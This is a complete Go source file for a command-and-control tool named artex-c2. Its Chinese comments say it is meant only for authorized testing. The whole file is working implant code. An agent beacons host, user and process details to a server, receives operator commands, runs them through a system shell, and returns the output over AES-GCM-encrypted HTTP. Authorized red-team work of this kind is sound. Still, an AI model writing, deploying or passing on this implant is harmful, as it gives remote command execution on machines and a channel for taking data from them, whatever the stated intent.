// artex-c2：最小可用的 HTTP Beacon C2（仅用于授权测试与内网验证）。
//
// 设计原则（为什么这么简单）：
//  1. 单二进制、双模式（-mode server / -mode agent），便于在隔离测试机上
//     「自己连自己」做端到端验证，不需要额外部署组件。
//  2. 只支持 HTTP beacon 一种协议。DNS/ICMP/SMB 那些属于规避检测范畴，
//     对「验证授权环境里能否回连」没有额外价值，反而扩大风险面。
//  3. 消息层加密：HKDF(token) 派生 AES-256-GCM 密钥，每条消息独立 nonce。
//     不是为了让流量「看起来正常」，而是防止 token 与命令在日志/代理里明文留存。
//  4. 服务端不执行任何来自 agent 的内容：agent 回传的只是命令输出文本，
//     服务端只把它存下来给人看。避免「C2 反过来被打成入口」。
package main

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/hkdf"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"log"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"time"
)

// ---------- 加密信封 ----------

func deriveKey(token string) []byte {
	k, err := hkdf.Key(sha256.New, []byte(token), []byte("artex-c2-v1"), "beacon", 32)
	if err != nil {
		log.Fatalf("派生密钥失败: %v", err)
	}
	return k
}

func seal(key, plain []byte) (string, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return "", err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return "", err
	}
	nonce := make([]byte, gcm.NonceSize())
	if _, err := io.ReadFull(rand.Reader, nonce); err != nil {
		return "", err
	}
	out := gcm.Seal(nonce, nonce, plain, nil)
	return base64.StdEncoding.EncodeToString(out), nil
}

func open(key []byte, b64 string) ([]byte, error) {
	raw, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		return nil, err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	if len(raw) < gcm.NonceSize() {
		return nil, fmt.Errorf("密文过短")
	}
	nonce, ct := raw[:gcm.NonceSize()], raw[gcm.NonceSize():]
	return gcm.Open(nil, nonce, ct, nil)
}

// ---------- 协议 ----------

type Beacon struct {
	AgentID  string `json:"agent_id"`
	Hostname string `json:"hostname"`
	OS       string `json:"os"`
	Arch     string `json:"arch"`
	PID      int    `json:"pid"`
	User     string `json:"user"`
	Interval int    `json:"interval"`
}

type Task struct {
	ID      string `json:"id"`
	Command string `json:"command"`
}

type TaskResult struct {
	AgentID string `json:"agent_id"`
	TaskID  string `json:"task_id"`
	Output  string `json:"output"`
	Exit    int    `json:"exit"`
}

type Session struct {
	Beacon   Beacon       `json:"beacon"`
	LastSeen time.Time    `json:"last_seen"`
	Results  []TaskResult `json:"results"`
}

// ---------- server ----------

type server struct {
	key      []byte
	dataDir  string
	mu       sync.Mutex
	sessions map[string]*Session
	tasks    map[string][]Task // agent_id -> 待执行队列
	seq      int
}

func (s *server) upsert(b Beacon) *Session {
	s.mu.Lock()
	defer s.mu.Unlock()
	sess, ok := s.sessions[b.AgentID]
	if !ok {
		sess = &Session{Beacon: b}
		s.sessions[b.AgentID] = sess
	}
	sess.Beacon = b // 每次信标刷新元信息
	sess.LastSeen = time.Now()
	return sess
}

func (s *server) handleBeacon(w http.ResponseWriter, r *http.Request) {
	body, _ := io.ReadAll(io.LimitReader(r.Body, 1<<20))
	plain, err := open(s.key, string(bytes.TrimSpace(body)))
	if err != nil {
		http.Error(w, "bad envelope", http.StatusBadRequest)
		s.logf("beacon 解密失败: %v", err)
		return
	}
	var b Beacon
	if err := json.Unmarshal(plain, &b); err != nil {
		http.Error(w, "bad json", http.StatusBadRequest)
		return
	}
	s.upsert(b)
	s.persist()
	// 回包：本次要执行的任务（最多 1 条，保持简单）
	s.mu.Lock()
	var next *Task
	if q := s.tasks[b.AgentID]; len(q) > 0 {
		t := q[0]
		s.tasks[b.AgentID] = q[1:]
		next = &t
	}
	s.mu.Unlock()
	resp := map[string]any{"ok": true, "task": next}
	enc, _ := seal(s.key, mustJSON(resp))
	w.Header().Set("Content-Type", "text/plain")
	_, _ = w.Write([]byte(enc))
}

func (s *server) handleResult(w http.ResponseWriter, r *http.Request) {
	body, _ := io.ReadAll(io.LimitReader(r.Body, 4<<20))
	plain, err := open(s.key, string(bytes.TrimSpace(body)))
	if err != nil {
		http.Error(w, "bad envelope", http.StatusBadRequest)
		return
	}
	var res TaskResult
	if err := json.Unmarshal(plain, &res); err != nil {
		http.Error(w, "bad json", http.StatusBadRequest)
		return
	}
	s.mu.Lock()
	if sess, ok := s.sessions[res.AgentID]; ok {
		sess.Results = append(sess.Results, res)
	}
	s.mu.Unlock()
	s.persist()
	s.logf("结果 agent=%s task=%s exit=%d bytes=%d", res.AgentID, res.TaskID, res.Exit, len(res.Output))
	enc, _ := seal(s.key, mustJSON(map[string]any{"ok": true}))
	_, _ = w.Write([]byte(enc))
}

func (s *server) handleSessions(w http.ResponseWriter, r *http.Request) {
	s.mu.Lock()
	out := make([]*Session, 0, len(s.sessions))
	for _, v := range s.sessions {
		out = append(out, v)
	}
	s.mu.Unlock()
	w.Header().Set("Content-Type", "application/json")
	_ = json.NewEncoder(w).Encode(map[string]any{"sessions": out})
}

// handleExec 是运维入口：给某个 agent 下发一条命令。运维接口用 Bearer token 保护。
func (s *server) handleExec(w http.ResponseWriter, r *http.Request) {
	var req struct {
		AgentID string `json:"agent_id"`
		Command string `json:"command"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "bad json", http.StatusBadRequest)
		return
	}
	if req.AgentID == "" || strings.TrimSpace(req.Command) == "" {
		http.Error(w, "agent_id / command 必填", http.StatusBadRequest)
		return
	}
	s.mu.Lock()
	s.seq++
	id := fmt.Sprintf("t%d", s.seq)
	s.tasks[req.AgentID] = append(s.tasks[req.AgentID], Task{ID: id, Command: req.Command})
	s.mu.Unlock()
	s.logf("下发 agent=%s task=%s cmd=%q", req.AgentID, id, truncate(req.Command, 120))
	w.Header().Set("Content-Type", "application/json")
	_ = json.NewEncoder(w).Encode(map[string]any{"task_id": id})
}

func (s *server) handleList(w http.ResponseWriter, r *http.Request) {
	s.mu.Lock()
	out := map[string][]Task{}
	for k, v := range s.tasks {
		out[k] = v
	}
	s.mu.Unlock()
	w.Header().Set("Content-Type", "application/json")
	_ = json.NewEncoder(w).Encode(out)
}

func (s *server) persist() {
	s.mu.Lock()
	b, err := json.MarshalIndent(map[string]any{"sessions": s.sessions, "tasks": s.tasks}, "", "  ")
	s.mu.Unlock()
	if err != nil {
		return
	}
	_ = os.MkdirAll(s.dataDir, 0o700)
	_ = os.WriteFile(filepath.Join(s.dataDir, "c2-state.json"), b, 0o600)
}

func (s *server) logf(format string, a ...any) {
	line := time.Now().Format("15:04:05") + " " + fmt.Sprintf(format, a...)
	fmt.Println(line)
	if s.dataDir != "" {
		_ = os.MkdirAll(s.dataDir, 0o700)
		f, err := os.OpenFile(filepath.Join(s.dataDir, "c2.log"), os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o600)
		if err == nil {
			_, _ = f.WriteString(line + "\n")
			_ = f.Close()
		}
	}
}

// authGuard 保护运维接口；beacon/result 走信封加密，不需要额外 header。
func authGuard(token string, h http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer "+token {
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		h(w, r)
	}
}

func runServer(addr, token, dataDir string) {
	s := &server{
		key: deriveKey(token), dataDir: dataDir,
		sessions: map[string]*Session{}, tasks: map[string][]Task{},
	}
	// 恢复上次状态（重启不丢会话）
	if b, err := os.ReadFile(filepath.Join(dataDir, "c2-state.json")); err == nil {
		var st struct {
			Sessions map[string]*Session `json:"sessions"`
			Tasks    map[string][]Task   `json:"tasks"`
		}
		if json.Unmarshal(b, &st) == nil {
			if st.Sessions != nil {
				s.sessions = st.Sessions
			}
			if st.Tasks != nil {
				s.tasks = st.Tasks
			}
		}
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/api/beacon", s.handleBeacon)
	mux.HandleFunc("/api/result", s.handleResult)
	mux.HandleFunc("/api/sessions", authGuard(token, s.handleSessions))
	mux.HandleFunc("/api/exec", authGuard(token, s.handleExec))
	mux.HandleFunc("/api/queue", authGuard(token, s.handleList))
	mux.HandleFunc("/healthz", func(w http.ResponseWriter, r *http.Request) { _, _ = w.Write([]byte("ok")) })
	s.logf("C2 server 监听 %s（beacon=/api/beacon 运维=/api/sessions|exec|queue）", addr)
	log.Fatal(http.ListenAndServe(addr, mux))
}

// ---------- agent ----------

func runAgent(serverURL, token string, interval time.Duration) {
	key := deriveKey(token)
	agentID := randomID(8)
	host, _ := os.Hostname()
	user := os.Getenv("USER")
	if user == "" {
		user = os.Getenv("USERNAME")
	}
	b := Beacon{
		AgentID: agentID, Hostname: host, OS: runtime.GOOS, Arch: runtime.GOARCH,
		PID: os.Getpid(), User: user, Interval: int(interval.Seconds()),
	}
	log.Printf("agent 启动 id=%s host=%s %s/%s", agentID, host, runtime.GOOS, runtime.GOARCH)

	client := &http.Client{Timeout: 30 * time.Second}
	for {
		enc, err := seal(key, mustJSON(b))
		if err != nil {
			log.Fatalf("封包失败: %v", err)
		}
		resp, err := client.Post(strings.TrimRight(serverURL, "/")+"/api/beacon", "text/plain", strings.NewReader(enc))
		if err != nil {
			log.Printf("信标失败: %v", err)
			time.Sleep(interval)
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		_ = resp.Body.Close()
		var reply struct {
			Task *Task `json:"task"`
		}
		if plain, derr := open(key, strings.TrimSpace(string(body))); derr == nil {
			_ = json.Unmarshal(plain, &reply)
		}
		if reply.Task != nil {
			log.Printf("收到任务 %s: %s", reply.Task.ID, truncate(reply.Task.Command, 120))
			out, code := execute(reply.Task.Command)
			res := TaskResult{AgentID: agentID, TaskID: reply.Task.ID, Output: out, Exit: code}
			encRes, _ := seal(key, mustJSON(res))
			if _, err := client.Post(strings.TrimRight(serverURL, "/")+"/api/result", "text/plain", strings.NewReader(encRes)); err != nil {
				log.Printf("回传失败: %v", err)
			}
		}
		time.Sleep(interval)
	}
}

// execute 执行一条命令并返回输出。刻意不做持久化/后台化——这个 C2 的用途是
// 「在授权环境里验证通道可用 + 临时取证」，不是长期驻留。
func execute(cmd string) (string, int) {
	var c *exec.Cmd
	if runtime.GOOS == "windows" {
		c = exec.Command("cmd", "/C", cmd)
	} else {
		c = exec.Command("/bin/sh", "-c", cmd)
	}
	out, err := c.CombinedOutput()
	code := 0
	if err != nil {
		code = 1
		if ee, ok := err.(*exec.ExitError); ok {
			code = ee.ExitCode()
		}
	}
	s := string(out)
	if len(s) > 256*1024 {
		s = s[:256*1024] + "\n...[截断]"
	}
	return s, code
}

// ---------- helpers ----------

func mustJSON(v any) []byte {
	b, _ := json.Marshal(v)
	return b
}

func randomID(n int) string {
	b := make([]byte, n)
	_, _ = io.ReadFull(rand.Reader, b)
	return fmt.Sprintf("%x", b)
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

func main() {
	mode := flag.String("mode", "server", "server | agent")
	addr := flag.String("addr", ":9443", "server 监听地址")
	url := flag.String("server", "http://127.0.0.1:9443", "agent 要连的 server 地址")
	token := flag.String("token", "", "共享密钥（必填，建议 32 字节随机）")
	dataDir := flag.String("data", "./c2data", "server 状态与会话落盘目录")
	interval := flag.Duration("interval", 5*time.Second, "agent 信标间隔")
	flag.Parse()

	if *token == "" {
		fmt.Fprintln(os.Stderr, "必须提供 -token（C2 的共享密钥）")
		os.Exit(2)
	}
	switch *mode {
	case "server":
		runServer(*addr, *token, *dataDir)
	case "agent":
		runAgent(*url, *token, *interval)
	default:
		fmt.Fprintln(os.Stderr, "-mode 只能是 server 或 agent")
		os.Exit(2)
	}
}
